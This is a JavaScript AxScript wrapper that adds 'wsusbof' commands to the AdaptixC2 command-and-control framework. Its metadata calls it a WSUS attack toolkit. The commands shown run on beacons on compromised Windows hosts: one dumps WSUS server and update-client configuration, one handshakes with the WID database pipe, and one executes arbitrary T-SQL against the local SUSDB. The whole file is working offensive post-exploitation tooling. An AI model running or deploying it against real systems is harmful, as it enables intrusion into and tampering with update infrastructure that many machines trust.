// wsusbof.axs — AdaptixC2 AxScript wrapper for the wsusbof BOF.
//
// Load via AdaptixClient → AxScript Manager → Load New.
// The compiled objects must sit next to this script as:
//   wsusbof.x64.o (and wsusbof.x86.o if built), per ax.arch().
//
// ax.bof_pack emits the standard Beacon wire format ([u32 len][bytes]),
// matching what wsusbof's go() unpacks via BeaconDataExtract.

var metadata = {
    name: "wsusbof",
    description: "WSUS attack toolkit: posture recon, WID TDS query, SUSDB update injection"
};

// ---------------------------------------------------------------- locate
var cmd_locate = ax.create_command(
    "wsusbof_locate",
    "Dump this host's WSUS server config (DB backend, content dir) and WU client policy (WUServer, HTTP/HTTPS)",
    "wsusbof_locate"
);

cmd_locate.setPreHook(function (id, cmdline, parsed_json, ...parsed_lines) {
    let bof_params = ax.bof_pack("cstr", ["locate"]);
    let bof_path = ax.script_dir() + "wsusbof." + ax.arch(id) + ".o";
    ax.execute_alias(id, cmdline, `execute bof "${bof_path}" ${bof_params}`, "Task: wsusbof locate");
});

// ---------------------------------------------------------------- test
var cmd_test = ax.create_command(
    "wsusbof_test",
    "TDS handshake + SELECT @@VERSION over the WID named pipe (run on the WSUS host)",
    "wsusbof_test -db SUSDB"
);
cmd_test.addArgFlagString("-pipe", "pipe", "WID named pipe path (default: \\\\.\\pipe\\MICROSOFT##WID\\tsql\\query)", "");
cmd_test.addArgFlagString("-db", "db", "Database name (default: SUSDB)", "");

cmd_test.setPreHook(function (id, cmdline, parsed_json, ...parsed_lines) {
    let pipe = parsed_json["pipe"] || "";
    let db   = parsed_json["db"]   || "";
    let bof_params = ax.bof_pack("cstr,cstr,cstr", ["test", pipe, db]);
    let bof_path = ax.script_dir() + "wsusbof." + ax.arch(id) + ".o";
    ax.execute_alias(id, cmdline, `execute bof "${bof_path}" ${bof_params}`, "Task: wsusbof test");
});

// ---------------------------------------------------------------- query
var cmd_query = ax.create_command(
    "wsusbof_query",
    "Run arbitrary T-SQL against the local WID named pipe and stream rows",
    "wsusbof_query \"SELECT name FROM sys.databases\""
);
cmd_query.addArgString("sql", true, "T-SQL batch to execute");
cmd_query.addArgFlagString("-pipe", "pipe", "WID named pipe path (default: \\\\.\\pipe\\MICROSOFT##WID\\tsql\\query)", "");
cmd_query.addArgFlagString("-db", "db", "Database name (default: SUSDB)", "");

cmd_query.setPreHook(function (id, cmdline, parsed_json, ...parsed_lines) {
    let sql  = parsed_json["sql"]  || "";
    let pipe = parsed_json["pipe"] || "";
    let db   = parsed_json["db"]   || "";
    let bof_params = ax.bof_pack("cstr,cstr,cstr,cstr", ["query", pipe, db, sql]);
    let bof_path = ax.script_dir() + "wsusbof." + ax.arch(id) + ".o";
    ax.execute_alias(id, cmdline, `execute bof "${bof_path}" ${bof_params}`, "Task: wsusbof query");
});

// ---------------------------------------------------------------- register
var group_wsusbof = ax.create_commands_group("wsusbof", [cmd_locate, cmd_test, cmd_query]);
ax.register_commands_group(group_wsusbof, ["beacon"], ["windows"], []);
